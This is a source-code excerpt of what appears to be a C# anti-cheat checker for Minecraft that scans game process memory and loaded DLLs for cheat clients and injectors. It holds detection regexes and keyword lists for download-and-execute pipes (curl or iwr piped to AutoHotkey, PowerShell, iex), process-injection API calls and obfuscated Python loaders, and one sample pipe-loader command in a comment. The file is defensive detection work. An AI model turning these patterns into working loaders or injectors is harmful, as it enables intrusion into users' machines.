        private const int WS_EX_TOPMOST = 0x00000008;
        private const int WS_EX_TRANSPARENT = 0x00000020;
        private const int WS_EX_LAYERED = 0x00080000;
        private const uint WDA_MONITOR = 0x00000001;
        private const uint WDA_EXCLUDEFROMCAPTURE = 0x00000011;

        private static AhoCorasick _ramAc;
        private static AhoCorasick _hostAc;
        private static AhoCorasick _browserHostAc;
        private static AhoCorasick BrowserHostAc
        {
            get
            {
                if (_browserHostAc == null)
                {
                    // For browsers: ONLY exact injected console/dialog UI markers (never generic cheat site names from tabs/history!)
                    List<SigDef> hs = new List<SigDef>();
                    Action<string, string> hadd = delegate(string pat, string lbl)
                    {
                        SigDef s = new SigDef();
                        s.Pattern = pat.ToLowerInvariant(); s.Label = lbl; s.Group = "hostinject";
                        s.Severity = "high"; s.RequireBoundary = false; s.RamScan = true; s.DiskScan = false;
                        hs.Add(s);
                    };
                    hadd("system " + "control panel", "System Control Panel (инжект в браузер)");
                    hadd("where to " + "inject?", "Диалог «Where to inject?»");
                    hadd("inject into " + "another process", "Меню «Inject into another process»");
                    hadd("select minecraft " + "window", "Окно «Select Minecraft Window»");
                    hadd("[1/3] verifying " + "access", "Стейдж инжекта «[1/3] Verifying access»");
                    hadd("[2/3] downloading " + "components", "Стейдж инжекта «[2/3] Downloading components»");
                    hadd("[3/3] completing " + "operation", "Стейдж инжекта «[3/3] Completing operation»");
                    _browserHostAc = new AhoCorasick(hs);
                }
                return _browserHostAc;
            }
        }
        private static AhoCorasick HostAc
        {
            get
            {
                if (_hostAc == null)
                {
                    List<SigDef> hs = new List<SigDef>();
                    Action<string, string> hadd = delegate(string pat, string lbl)
                    {
                        SigDef s = new SigDef();
                        s.Pattern = pat.ToLowerInvariant(); s.Label = lbl; s.Group = "hostinject";
                        s.Severity = "high"; s.RequireBoundary = false; s.RamScan = true; s.DiskScan = false;
                        hs.Add(s);
                    };
                    // Split literals so enjoy.bat itself never contains contiguous signatures in memory!
                    hadd("system " + "control panel", "Консоль System Control Panel (SystemDLC)");
                    hadd("system " + "injection", "Инжектор System Injection (SystemDLC)");
                    hadd("where to " + "inject?", "Диалог «Where to inject?» (SystemDLC)");
                    hadd("inject into " + "another process", "Меню «Inject into another process» (SystemDLC)");
                    hadd("inject into " + "this process", "Меню «Inject into this process» (SystemDLC)");
                    hadd("select minecraft " + "window", "Выбор окна «Select Minecraft Window» (SystemDLC)");
                    hadd("game window " + "found:", "Лоадер «Game window found:» (SystemDLC)");
                    hadd("[1/3] verifying " + "access", "Стейдж инжекта «[1/3] Verifying access» (SystemDLC)");
                    hadd("[2/3] downloading " + "components", "Стейдж инжекта «[2/3] Downloading components» (SystemDLC)");
                    hadd("[3/3] completing " + "operation", "Стейдж инжекта «[3/3] Completing operation» (SystemDLC)");
                    hadd("system client - " + "advanced minecraft", "Веб-лоадер System Client (systemdlc.com)");
                    hadd("systemdlc." + "com/account", "Страница лоадера systemdlc.com/account");
                    hadd("выбор чистого " + "клиента", "Меню подмены «Выбор чистого клиента» (SystemDLC)");
                    hadd("клиент загрузится в " + "это окно", "Окно переноса в чистый клиент (SystemDLC)");
                    hadd("stream" + "bypass", "Модуль StreamBypass (скрытие от демки экрана)");
                    hadd("system" + "loader", "Лоадер System Loader (SystemDLC)");
                    hadd("system " + "loader", "Лоадер System Loader (SystemDLC)");
                    hadd("system" + "dlc", "Чит-клиент SystemDLC");
                    hadd("liminar" + "ghost", "Чит-клиент Liminar Ghost");
                    hadd("liminar" + "client", "Чит-клиент Liminar Client");
                    hadd("night" + "dlc", "Чит-клиент NightDLC");
                    hadd("specta" + "dlc", "Чит-клиент SpectaDLC");
                    hadd("divine" + "dlc", "Чит-клиент DivineDLC");
                    hadd("zenith" + "dlc", "Чит-клиент ZenithDLC");
                    hadd("nursultan." + "fun", "Чит-клиент Nursultan");
                    hadd("expensive." + "su", "Чит-клиент Expensive");
                    hadd("celestial" + "client", "Чит-клиент Celestial");
                    hadd("vape." + "gg", "Чит-клиент Vape");
                    hadd("slinky." + "gg", "Чит-клиент Slinky");
                    hadd("doomsday" + "client", "Чит-клиент Doomsday");
                    hadd("cat" + "lavan", "Чит-клиент Catlavan");
                    hadd("eva" + "ware", "Чит-клиент EvaWare");
                    hadd("rockstar." + "moscow", "Чит-клиент RockStar");
                    hadd("extreme" + "injector", "DLL-инжектор Extreme Injector");
                    _hostAc = new AhoCorasick(hs);
                }
                return _hostAc;
            }
        }
        private static AhoCorasick RamAc
        {
            get
            {
                if (_ramAc == null)
                {
                    List<SigDef> ramSigs = new List<SigDef>();
                    foreach (SigDef s in SignatureDatabase.All)
                    {
                        if (s.RamScan) ramSigs.Add(s);
                    }
                    _ramAc = new AhoCorasick(ramSigs);
                }
                return _ramAc;
            }
        }

        public static ProcessScanResult ScanProcess(int pid, string procName, string cmdLine, DateTime? startTime)
        {
            Stopwatch sw = Stopwatch.StartNew();
            ProcessScanResult res = new ProcessScanResult();
            res.Pid = pid;
            res.ProcessName = procName ?? "";
            res.CommandLine = cmdLine ?? "";
            if (startTime.HasValue)
            {
                res.StartTime = startTime.Value.ToString("yyyy-MM-dd HH:mm:ss");
                TimeSpan up = DateTime.Now - startTime.Value;
                res.Uptime = string.Format("{0}ч {1}м {2}с", (int)up.TotalHours, up.Minutes, up.Seconds);
            }

            // 1. Parse JVM command line arguments (gameDir, version, username, suspicious agents)
            AnalyzeJvmCommandLine(res);

            // 2. Inspect loaded DLL modules
            InspectProcessModules(res);

            // 3. Open process & scan committed RAM regions
            IntPtr hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid);
            if (hProc == IntPtr.Zero)
            {
                int err = Marshal.GetLastWin32Error();
                res.Status = "access_denied";
                res.StatusNote = string.Format("Нет доступа к памяти процесса (Win32 error {0}). Запустите чекер от имени Администратора.", err);
                sw.Stop();
                res.ScanTimeMs = Math.Round(sw.Elapsed.TotalMilliseconds, 1);
                return res;
            }

            try
            {
                Dictionary<string, RamMatch> hits = new Dictionary<string, RamMatch>(StringComparer.Ordinal);
                ulong addr = 0x10000;
                ulong maxAddr = IntPtr.Size == 8 ? 0x00007FFFFFFF0000UL : 0x7FFF0000UL;
                const int CHUNK_SIZE = 4 * 1024 * 1024; // 4 MB streaming chunk
                const ulong MAX_SCAN_BYTES = 2UL * 1024UL * 1024UL * 1024UL; // cap at 2 GB committed memory
                byte[] buf = new byte[CHUNK_SIZE];
                ulong totalRead = 0;

                MEMORY_BASIC_INFORMATION mbi;
                uint mbiSize = (uint)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION));

                while (addr < maxAddr && totalRead < MAX_SCAN_BYTES)
                {
                    // Fast safety timeout 15s per JVM process
                    if (sw.ElapsedMilliseconds > 15000)
                    {
                        res.StatusNote = "Сканирование ограничено 15с — проверены основные области памяти.";
                        break;
                    }

                    IntPtr qRes = VirtualQueryEx(hProc, (IntPtr)addr, out mbi, mbiSize);
                    if (qRes == IntPtr.Zero) break;

                    ulong regionBase = (ulong)mbi.BaseAddress.ToInt64();
                    ulong regionSize = (ulong)mbi.RegionSize.ToInt64();
                    if (regionSize == 0) break;
                    ulong nextAddr = regionBase + regionSize;
                    if (nextAddr <= addr) break;
                    addr = nextAddr;

                    if (mbi.State != MEM_COMMIT) continue;
                    if ((mbi.Protect & PAGE_NOACCESS) != 0 || (mbi.Protect & PAGE_GUARD) != 0) continue;

                    // Focus on MEM_PRIVATE (JVM heap, metaspace, native allocs, injected DLLs) and MEM_MAPPED (JAR/zip maps)
                    bool isPrivate = (mbi.Type == MEM_PRIVATE);
                    bool isMapped = (mbi.Type == MEM_MAPPED);
                    if (!isPrivate && !isMapped) continue;

                    bool isRwx = (mbi.Protect & PAGE_EXECUTE_READWRITE) != 0 || (mbi.Protect & PAGE_EXECUTE_WRITECOPY) != 0;
                    if (isPrivate && isRwx) res.RwxPrivateRegions++;

                    string regionTag = isPrivate ? (isRwx ? "PRIV-RWX" : "PRIV") : "MAPPED";
                    res.RegionsScanned++;

                    ulong offset = 0;
                    bool checkedPeHeader = false;
                    while (offset < regionSize && totalRead < MAX_SCAN_BYTES)
                    {
                        int toRead = (int)Math.Min((ulong)CHUNK_SIZE, regionSize - offset);
                        IntPtr bytesReadPtr;
                        if (ReadProcessMemory(hProc, (IntPtr)(regionBase + offset), buf, (IntPtr)toRead, out bytesReadPtr))
                        {
                            int n = bytesReadPtr.ToInt32();
                            if (n > 0)
                            {
                                totalRead += (ulong)n;

                                // Detect manual-mapped PE (MZ + PE\0\0 header) inside unbacked MEM_PRIVATE memory!
                                if (!checkedPeHeader && isPrivate && n >= 256)
                                {
                                    checkedPeHeader = true;
                                    if (buf[0] == 0x4D && buf[1] == 0x5A) // 'M','Z'
                                    {
                                        int peOff = BitConverter.ToInt32(buf, 0x3C);
                                        if (peOff > 0x40 && peOff + 4 < n &&
                                            buf[peOff] == 0x50 && buf[peOff + 1] == 0x45 &&
                                            buf[peOff + 2] == 0x00 && buf[peOff + 3] == 0x00)
                                        {
                                            res.UnbackedPeCount++;
                                            if (res.UnbackedPeDetails.Count < 8)
                                            {
                                                res.UnbackedPeDetails.Add(string.Format("Обнаружен PE/DLL заголовок в MEM_PRIVATE @ 0x{0:X} (размер {1} КБ, {2}) — возможный Manual-Map инжект!",
                                                    regionBase, regionSize / 1024, regionTag));
                                            }
                                        }
                                    }
                                }

                                // Fast skip all-zero chunks (common in pre-committed JVM heaps!)
                                if (!IsMostlyZeroSample(buf, n))
                                {
                                    RamAc.ScanAsciiBuffer(buf, n, regionBase + offset, regionTag, hits);
                                    RamAc.ScanUtf16LeBuffer(buf, n, regionBase + offset, regionTag, hits);
                                }
                            }
                        }
                        else
                        {
                            break;
                        }
                        offset += (ulong)toRead;
                    }
                }

                res.ScannedMb = Math.Round((double)totalRead / (1024.0 * 1024.0), 1);
                res.Status = "ok";

                List<RamMatch> sorted = new List<RamMatch>(hits.Values);
                foreach (RamMatch rmItem in sorted) rmItem.Pid = pid;
                if (!string.IsNullOrEmpty(res.DetectedUsername))
                {
                    string uLow = res.DetectedUsername.ToLowerInvariant();
                    sorted.RemoveAll(delegate(RamMatch rm)
                    {
                        if (!uLow.Contains(rm.Pattern)) return false;
                        // Keep only if any sample shows real code/class/module evidence (not just the player's own nickname!)
                        foreach (string sp in rm.Samples)
                        {
                            string sl = sp.ToLowerInvariant();
                            if (sl.Contains(".class") || sl.Contains("/mixin/") || sl.Contains("/module") || sl.Contains("clickgui") || sl.Contains(".jar"))
                                return false;
                        }
                        return true;
                    });
                }
                sorted.Sort(delegate(RamMatch a, RamMatch b)
                {
                    int sa = SevOrder(a.Severity);
                    int sb = SevOrder(b.Severity);
                    if (sa != sb) return sa.CompareTo(sb);
                    return b.HitCount.CompareTo(a.HitCount);
                });
                res.RamMatches = sorted;
            }
            catch (Exception ex)
            {
                res.Status = "error";
                res.StatusNote = ex.Message;
            }
            finally
            {
                CloseHandle(hProc);
            }

            sw.Stop();
            res.ScanTimeMs = Math.Round(sw.Elapsed.TotalMilliseconds, 1);
            return res;
        }

        // Live ±radius bytes RAM context reader for the interactive Inspector ("что было ДО и ПОСЛЕ совпадения")
        public static List<string> ReadLiveContextAround(int pid, ulong targetAddr, string pattern, int radiusBytes)
        {
            List<string> lines = new List<string>();
            if (pid <= 4 || targetAddr < 0x10000UL) return lines;
            IntPtr hProc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, false, pid);
            if (hProc == IntPtr.Zero) return lines;
            try
            {
                ulong startAddr = targetAddr > (ulong)radiusBytes ? (targetAddr - (ulong)radiusBytes) : 0x10000UL;
                ulong endAddr = targetAddr + (ulong)radiusBytes;
                MEMORY_BASIC_INFORMATION mbi;
                if (VirtualQueryEx(hProc, (IntPtr)targetAddr, out mbi, (uint)Marshal.SizeOf(typeof(MEMORY_BASIC_INFORMATION))) != IntPtr.Zero)
                {
                    if (mbi.State != MEM_COMMIT || (mbi.Protect & PAGE_NOACCESS) != 0 || (mbi.Protect & PAGE_GUARD) != 0)
                        return lines;
                    ulong regBase = (ulong)mbi.BaseAddress.ToInt64();
                    ulong regEnd = regBase + (ulong)mbi.RegionSize.ToInt64();
                    if (startAddr < regBase) startAddr = regBase;
                    if (endAddr > regEnd) endAddr = regEnd;
                }
                if (endAddr <= startAddr) return lines;
                int totalLen = (int)Math.Min(4096UL, endAddr - startAddr);
                byte[] buf = new byte[totalLen];
                IntPtr readPtr;
                if (!ReadProcessMemory(hProc, (IntPtr)startAddr, buf, (IntPtr)totalLen, out readPtr)) return lines;
                int n = readPtr.ToInt32();
                if (n <= 0) return lines;
                int hitRel = (int)(targetAddr - startAddr);
                bool foundHitLine = false;

                // Extract readable ASCII runs (len >= 4) with offset relative to hit!
                int i = 0;
                while (i < n)
                {
                    if (buf[i] >= 32 && buf[i] <= 126)
                    {
                        int s = i;
                        while (i < n && buf[i] >= 32 && buf[i] <= 126) i++;
                        int runLen = i - s;
                        if (runLen >= 4 || (s <= hitRel && i >= hitRel))
                        {
                            string chunk = Encoding.ASCII.GetString(buf, s, runLen).Trim();
                            if (chunk.Length >= 3)
                            {
                                int rel = s - hitRel;
                                bool isHit = (!string.IsNullOrEmpty(pattern) && chunk.IndexOf(pattern, StringComparison.OrdinalIgnoreCase) >= 0) ||
                                             (s <= hitRel && i >= hitRel);
                                if (isHit) foundHitLine = true;
                                string offStr = rel == 0 ? " +0x000" : (rel > 0 ? string.Format(" +0x{0:X3}", rel) : string.Format(" -0x{0:X3}", -rel));
                                lines.Add(string.Format("{0}{1} │ {2}", isHit ? ">>" : "  ", offStr, chunk));
                            }
                        }
                    }
                    else i++;
                }

                // If match wasn't in ASCII (e.g., UTF-16LE Java String) or too few lines, also extract UTF-16LE runs!
                if (!foundHitLine || lines.Count < 3)
                {
                    List<string> uLines = new List<string>();
                    int align = hitRel & 1;
                    int j = align;
                    while (j + 1 < n)
                    {
                        if (buf[j + 1] == 0 && buf[j] >= 32 && buf[j] <= 126)
                        {
                            int s = j;
                            StringBuilder u = new StringBuilder();
                            while (j + 1 < n && buf[j + 1] == 0 && buf[j] >= 32 && buf[j] <= 126)
                            {
                                u.Append((char)buf[j]);
                                j += 2;
                            }
                            string chunk = u.ToString().Trim();
                            if (chunk.Length >= 3)
                            {
                                int rel = s - hitRel;
                                bool isHit = (!string.IsNullOrEmpty(pattern) && chunk.IndexOf(pattern, StringComparison.OrdinalIgnoreCase) >= 0) ||
                                             (s <= hitRel && j >= hitRel);
                                string offStr = rel == 0 ? " +0x000" : (rel > 0 ? string.Format(" +0x{0:X3}", rel) : string.Format(" -0x{0:X3}", -rel));
                                uLines.Add(string.Format("{0}{1} │ [UTF16] {2}", isHit ? ">>" : "  ", offStr, chunk));
                            }
                        }
                        else j += 2;
                    }
                    if (uLines.Count > 0)
                    {
                        if (!foundHitLine) lines = uLines;
                        else lines.AddRange(uLines);
                    }
                }
            }
            catch { }
            finally { CloseHandle(hProc); }
            return lines;
        }

        private static bool IsMostlyZeroSample(byte[] buf, int n)
        {
            // Sample every 1024 bytes; if every sampled byte is 0, check finely every 64 bytes
            for (int i = 0; i < n; i += 1024)
            {
                if (buf[i] != 0) return false;
            }
            for (int i = 0; i < n; i += 64)
            {
                if (buf[i] != 0) return false;
            }
            return true;
        }

        private static int SevOrder(string s)
        {
            if (s == "high") return 0;
            if (s == "medium") return 1;
            return 2;
        }

        private static void AnalyzeJvmCommandLine(ProcessScanResult res)
        {
            string cmd = res.CommandLine;
            if (string.IsNullOrEmpty(cmd)) return;

            // Extract --gameDir, --version, --username
            Match mDir = Regex.Match(cmd, "--gameDir\\s+(?:\"([^\"]+)\"|(\\S+))", RegexOptions.IgnoreCase);
            if (mDir.Success) res.DetectedGameDir = mDir.Groups[1].Success ? mDir.Groups[1].Value : mDir.Groups[2].Value;

            Match mVer = Regex.Match(cmd, "--version\\s+(?:\"([^\"]+)\"|(\\S+))", RegexOptions.IgnoreCase);
            if (mVer.Success) res.DetectedVersion = mVer.Groups[1].Success ? mVer.Groups[1].Value : mVer.Groups[2].Value;

            Match mUsr = Regex.Match(cmd, "--username\\s+(?:\"([^\"]+)\"|(\\S+))", RegexOptions.IgnoreCase);
            if (mUsr.Success) res.DetectedUsername = mUsr.Groups[1].Success ? mUsr.Groups[1].Value : mUsr.Groups[2].Value;

            // Detect JVM agent injections & anti-attach flags
            foreach (Match m in Regex.Matches(cmd, "-(javaagent|agentpath|agentlib):(?:\"([^\"]+)\"|(\\S+))", RegexOptions.IgnoreCase))
            {
                string val = m.Value;
                string low = val.ToLowerInvariant();
                // Ignore harmless standard IDE/jdwp/fabric/authlib-injector unless suspicious
                if (!low.Contains("authlib-injector"))
                {
                    res.JvmFlagsAlerts.Add("Обнаружен JVM-агент в аргументах запуска: " + val);
                }
            }
            if (cmd.IndexOf("DisableAttachMechanism", StringComparison.OrdinalIgnoreCase) >= 0)
            {
                res.JvmFlagsAlerts.Add("Флаг -XX:+DisableAttachMechanism (блокировка подключения JVM-инспекторов / возможный анти-SS).");
            }
            if (cmd.IndexOf("noverify", StringComparison.OrdinalIgnoreCase) >= 0 || cmd.IndexOf("Xverify:none", StringComparison.OrdinalIgnoreCase) >= 0)
            {
                res.JvmFlagsAlerts.Add("Отключена верификация байткода JVM (-noverify / -Xverify:none) — часто используется чит-лоадерами.");
            }
            // Detect Fabric/Quilt hidden mods injected via -Dfabric.addMods= or -Dloader.addMods= (bypassing .minecraft\mods!)
            foreach (Match m in Regex.Matches(cmd, "-D(?:fabric|loader|quilt)\\.addMods=(?:\"([^\"]+)\"|(\\S+))", RegexOptions.IgnoreCase))
            {
                string rawVal = m.Groups[1].Success ? m.Groups[1].Value : m.Groups[2].Value;
                if (string.IsNullOrWhiteSpace(rawVal)) continue;
                res.JvmFlagsAlerts.Add("Скрытая подгрузка мода через флаг JVM (" + m.Value + ") — в обход папки mods!");
                foreach (string part in rawVal.Split(new char[] { ';', ',' }, StringSplitOptions.RemoveEmptyEntries))
                {
                    string tp = part.Trim().Trim('"');
                    if (!string.IsNullOrEmpty(tp) && !res.ExtraModPaths.Contains(tp)) res.ExtraModPaths.Add(tp);
                }
            }
        }

        private static void InspectProcessModules(ProcessScanResult res)
        {
            try
            {
                Process p = Process.GetProcessById(res.Pid);
                string winDir = Environment.GetFolderPath(Environment.SpecialFolder.Windows).ToLowerInvariant();
                foreach (ProcessModule mod in p.Modules)
                {
                    string path = mod.FileName ?? "";
                    string low = path.ToLowerInvariant();
                    string fn = Path.GetFileName(low);

                    // Check against known cheat signatures in DLL path/name
                    foreach (SigDef sig in SignatureDatabase.All)
                    {
                        if (sig.DiskScan && low.Contains(sig.Pattern))
                        {
                            res.SuspiciousDlls.Add(string.Format("[СИГНАТУРА: {0}] {1}", sig.Label, path));
                            break;
                        }
                    }

                    // Flag DLLs loaded from suspicious locations (Temp, Downloads, Desktop, Recycle Bin)
                    bool isLegitTempJni = fn.StartsWith("jna") || fn.StartsWith("lwjgl") || fn.StartsWith("glfw") ||
                                          fn.StartsWith("openal") || fn.StartsWith("jansi") || fn.StartsWith("sqlite") ||
                                          fn.StartsWith("opus") || fn.StartsWith("netty") || fn.StartsWith("libopus") ||
                                          fn.StartsWith("librnnoise") || fn.StartsWith("libspeex") || fn.StartsWith("liblame") ||
                                          fn.StartsWith("libvosk") || fn.StartsWith("mediaplayerinfo") ||
                                          fn.StartsWith("discord_game_sdk") || fn.StartsWith("zstd") ||
                                          fn.StartsWith("snappy") || fn.StartsWith("lz4") || fn.StartsWith("jemalloc");
                    bool isKnownOverlay = low.Contains("\\medal\\") || low.Contains("\\overwolf\\") || low.Contains("\\obs-studio\\") ||
                                          low.Contains("\\rivatuner") || low.Contains("\\msi afterburner\\") ||
                                          low.Contains("\\nvidia") || low.Contains("\\amd\\") || low.Contains("\\geforce") ||
                                          low.Contains("\\discord\\") || low.Contains("\\steam\\") || low.Contains("\\xbox") ||
                                          low.Contains("\\reshade") || low.Contains("\\bandicam") || low.Contains("\\steelseries") ||
                                          low.Contains("\\razer") || low.Contains("\\logitech") || low.Contains("\\icue") ||
                                          low.Contains("\\corsair") || low.Contains("\\playclaw") || low.Contains("\\outplayed");
                    if (!low.StartsWith(winDir) && !low.Contains("\\java\\") && !low.Contains("\\jdk") &&
                        !low.Contains("\\jre") && !low.Contains("\\runtime\\") && !low.Contains("\\lwjgl") &&
                        !low.Contains("\\program files\\"))
                    {
                        if (low.Contains("\\downloads\\") || low.Contains("\\desktop\\") ||
                            low.Contains("\\$recycle.bin\\") ||
                            (low.Contains("\\temp\\") && !isLegitTempJni))
                        {
                            string entry = "[ПОДОЗРИТЕЛЬНЫЙ ПУТЬ DLL] " + path;
                            if (!res.SuspiciousDlls.Contains(entry)) res.SuspiciousDlls.Add(entry);
                        }
                        else if (low.EndsWith(".dll") && !isLegitTempJni && !isKnownOverlay &&
                                 !fn.StartsWith("discord") && !fn.StartsWith("obs") && !fn.StartsWith("rtss") && !fn.StartsWith("vulkan") &&
                                 !fn.StartsWith("nv") && !fn.StartsWith("amd") && !fn.StartsWith("ati") && !fn.StartsWith("ig") &&
                                 !fn.StartsWith("msvcp") && !fn.StartsWith("vcruntime") && !fn.StartsWith("api-ms-") && !fn.StartsWith("concrt") &&
                                 !fn.StartsWith("ucrtbase") && !fn.StartsWith("shaderc") && !fn.StartsWith("lib") &&
                                 !fn.StartsWith("freetype") && !fn.StartsWith("harfbuzz") && !fn.StartsWith("tinyfd") &&
                                 !fn.StartsWith("stb") && !fn.StartsWith("assimp"))
                        {
                            // InjGen-style heuristic: custom unsigned native JNI DLL with empty CompanyName & ProductName loaded into javaw.exe!
                            try
                            {
                                FileVersionInfo fvi = FileVersionInfo.GetVersionInfo(path);
                                if (string.IsNullOrWhiteSpace(fvi.CompanyName) && string.IsNullOrWhiteSpace(fvi.ProductName))
                                {
                                    string entry = "[JNI/Native DLL без подписи] " + path;
                                    if (!res.SuspiciousDlls.Contains(entry)) res.SuspiciousDlls.Add(entry);
                                }
                            }
                            catch { }
                        }
                    }
                }
            }
            catch { }
        }

        private static readonly Regex PyTupleSplitRx = new Regex("\\(\\s*['\"][^'\"]{1,10}['\"]\\s*,\\s*['\"][^'\"]{1,10}['\"]\\s*\\)\\s*\\[0\\]", RegexOptions.Compiled);
        private static readonly Regex PyChrChainRx = new Regex("chr\\s*\\(\\s*\\d{2,3}\\s*\\)\\s*\\+\\s*chr\\s*\\(\\s*\\d{2,3}\\s*\\)", RegexOptions.Compiled);
        private static readonly Regex LongHexPayloadRx = new Regex("[0-9a-f]{120,}", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex PyInlineExecDecodeRx = new Regex("(?:exec|eval)\\s*\\([^\\r\\n]{0,220}(?:b64decode|fromhex|b85decode|decompress|marshal\\.loads)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex PyInlineCompileDecodeRx = new Regex("compile\\s*\\([^\\r\\n]{0,180}(?:b64decode|fromhex|decompress)", RegexOptions.IgnoreCase | RegexOptions.Compiled);

        private static bool HasInlinePythonPayload(string low)
        {
            return PyInlineExecDecodeRx.IsMatch(low) || PyInlineCompileDecodeRx.IsMatch(low);
        }

        // Detects polymorphic obfuscated Python IDLE injector/loader stubs (SystemDLC account/loader: vars(__builtins__) / getattr(__builtins__) + tuple-split / chr-chain / zlib / XOR / hex / base64)
        public static string DetectObfuscatedPythonLoader(string text)
        {
            if (string.IsNullOrEmpty(text) || text.Length < 18) return null;
            string low = text.ToLowerInvariant();
            if (low.Contains("enjoy.bat") || low.Contains("detectobfuscatedpythonloader") || low.Contains("mcsschecker")) return null;

            bool hasBuiltins = low.Contains("vars(__builtins__)") || low.Contains("getattr(__builtins__") ||
                               (low.Contains("__builtins__") && (low.Contains("'getatt'+'r'") || low.Contains("next(") || low.Contains("bytearr")));
            bool hasTupleSplit = PyTupleSplitRx.IsMatch(low);
            bool hasChrChain = PyChrChainRx.IsMatch(low);
            bool hasLongHex = LongHexPayloadRx.IsMatch(low);
            bool hasXorZip = low.Contains("for ") && low.Contains(" in zip(") && low.Contains("^");

            bool hasKnownStubTokens = low.Contains("('ex','ec')") || low.Contains("('e','xec')") || low.Contains("('exe','c')") ||
                                      low.Contains("('__impor','t__')") || low.Contains("('__imp','ort__')") ||
                                      low.Contains("('f','romhex')") || low.Contains("'deco'+'mpress'") || low.Contains("'de'+'compress'") ||
                                      low.Contains("'bytearr'+'ay'") || low.Contains("'byte'+'array'") ||
                                      low.Contains("chr(95)+chr(105)+chr(109)+chr(112)") ||
                                      low.Contains("chr(122)+chr(108)+chr(105)") ||
                                      low.Contains("chr(102)+chr(114)+chr(111)+chr(109)");

            if (hasKnownStubTokens)
                return "Полиморфный Python IDLE-лоадер (сигнатура SystemDLC: vars/getattr(__builtins__) + split exec / chr-импорт / zlib / XOR / hex)";

            if (hasBuiltins && (hasTupleSplit || hasChrChain || hasLongHex || hasXorZip ||
                                low.Contains("b64decode") || low.Contains("fromhex") || low.Contains("decompress") || low.Contains("compress")))
                return "Полиморфный обфусцированный Python-инжектор через __builtins__ + скрытый декодер (SystemDLC / IDLE loader)";

            if (hasChrChain && (hasXorZip || hasLongHex))
                return "Обфусцированный Python XOR/hex стейджер-лоадер (chr-цепочки + XOR/hex пейлоад)";

            // Catch direct hex-encoded Python ctypes/VirtualAlloc loaders: exec(bytes.fromhex('696d706f7274...').decode())!
            if ((low.Contains("bytes.fromhex") || low.Contains("fromhex(")) &&
                (hasLongHex || low.Contains("696d706f7274") || low.Contains("5669727475616c416c6c6f63")) &&
                (low.Contains(".decode(") || low.Contains("exec(") || low.Contains("eval(") || low.Contains("696d706f7274")))
                return "Hex-закодированный Python-лоадер (bytes.fromhex(...).decode() — ctypes/VirtualAlloc инжектор SystemDLC)";

            if (HasInlinePythonPayload(low))
                return "Скрытый Python-пейлоад (exec/eval + base64/hex + zlib/marshal decompress)";

            bool hasWinInject = low.Contains("writeprocessmemory") || low.Contains("ntwritevirtualmemory") ||
                                low.Contains("createremotethread") || low.Contains("virtualallocex") ||
                                low.Contains("import pymem") || low.Contains("from pymem") || low.Contains("pymem.pymem") ||
                                low.Contains("readwritememory");
            bool hasTargetOrCtypes = low.Contains("javaw") || low.Contains("minecraft") || low.Contains("openprocess") || low.Contains("ctypes") || low.Contains("kernel32");
            if (hasWinInject && hasTargetOrCtypes)
                return "Python-инжектор памяти процесса (OpenProcess / WriteProcessMemory / CreateRemoteThread / pymem)";

            bool hasDecode = low.Contains("b64decode") || low.Contains("fromhex") || low.Contains("b85decode");
            if (low.Contains("shellexecute") && low.Contains("runas") && (low.Contains("temp") || low.Contains("javaw") || low.Contains("loader") || hasDecode))
                return "Python-скрипт с UAC-повышением прав (ShellExecute runas) для запуска лоадера";

            return null;
        }

        private static readonly Regex PipeToAhkRx = new Regex("(?:curl|iwr|irm|wget|invoke-webrequest|invoke-restmethod|certutil|bitsadmin)[^\\r\\n|]{1,220}\\|[^\\r\\n]{0,140}autohotkey[a-z0-9_.-]*\\.exe(?:[\"']?\\s+\\*)?", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex AhkStdinFlagRx = new Regex("autohotkey[a-z0-9_.-]*\\.exe[\"']?\\s+\\*(?:\\s|$|[\"&|;])", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex PipeToInterpreterRx = new Regex("(?:curl|iwr|irm|wget|invoke-webrequest|invoke-restmethod)[^\\r\\n|]{1,200}https?://[^\\r\\n|]{4,180}\\|[^\\r\\n]{0,100}(?:autohotkey|pythonw?|pyw?\\.exe|powershell|pwsh|mshta|cscript|wscript|\\biex\\b|invoke-expression)", RegexOptions.IgnoreCase | RegexOptions.Compiled);
        private static readonly Regex AhkDllCallInjectRx = new Regex("dllcall\\s*\\([^\\r\\n]{0,160}(?:openprocess|virtualallocex|writeprocessmemory|createremotethread|ntallocatevirtualmemory|ntwritevirtualmemory|rtlmovememory|virtualprotect|loadlibrary|createprocess|ntunmapviewofsection)", RegexOptions.IgnoreCase | RegexOptions.Compiled);

        public static bool IsAutoHotkeyExeName(string fnLow)
        {
            if (string.IsNullOrEmpty(fnLow)) return false;
            return fnLow == "autohotkey.exe" || fnLow == "autohotkeyu64.exe" || fnLow == "autohotkeyu32.exe" ||
                   fnLow == "autohotkeya32.exe" || fnLow == "autohotkey64.exe" || fnLow == "autohotkey32.exe" ||
                   fnLow == "autohotkeyux.exe";
        }

        private static readonly string[] LegitInstallerUrlTokens = new string[]
        {
            "astral.sh/", "spicetify/", "get.scoop.sh", "community.chocolatey.org", "chocolatey.org/install",
            "bun.sh/", "deno.land/", "starship.rs/", "ohmyposh.dev/", "christitus.com/", "massgrave.dev/",
            "get.activated.win", "claude.ai/", "ollama.com/", "rustup.rs", "aka.ms/", "dotnet.microsoft.com/",
            "pnpm.io/", "fly.io/", "mise.jdx.dev/", "volta.sh/", "brew.sh/", "get.pnpm.io/", "get.docker.com",
            "nixos.org/", "scoop.sh", "winget", "githubusercontent.com/spicetify", "githubusercontent.com/scoopinstaller",
            "githubusercontent.com/ohmyzsh", "githubusercontent.com/nvm-sh", "githubusercontent.com/chocolatey"
        };

        // Detects fileless stdin pipe loaders: e.g. curl -s http://<ip>/path | "...\AutoHotkeyU64.exe" *  (and python/ps/iex pipe variants)
        public static string DetectFilelessPipeLoader(string text, out string snippet)
        {
            snippet = "";
            if (string.IsNullOrEmpty(text) || text.Length < 12) return null;
            string low = text.ToLowerInvariant();
            if (low.Contains("enjoy.bat") || low.Contains("mcsschecker") || low.Contains("detectfilelesspipeloader") || low.Contains("detectahkinjectorcode"))
                return null;

            Match m = PipeToAhkRx.Match(text);
            if (m.Success)
            {
                snippet = ExtractLineAroundMatch(text, m.Index, m.Length, 180);
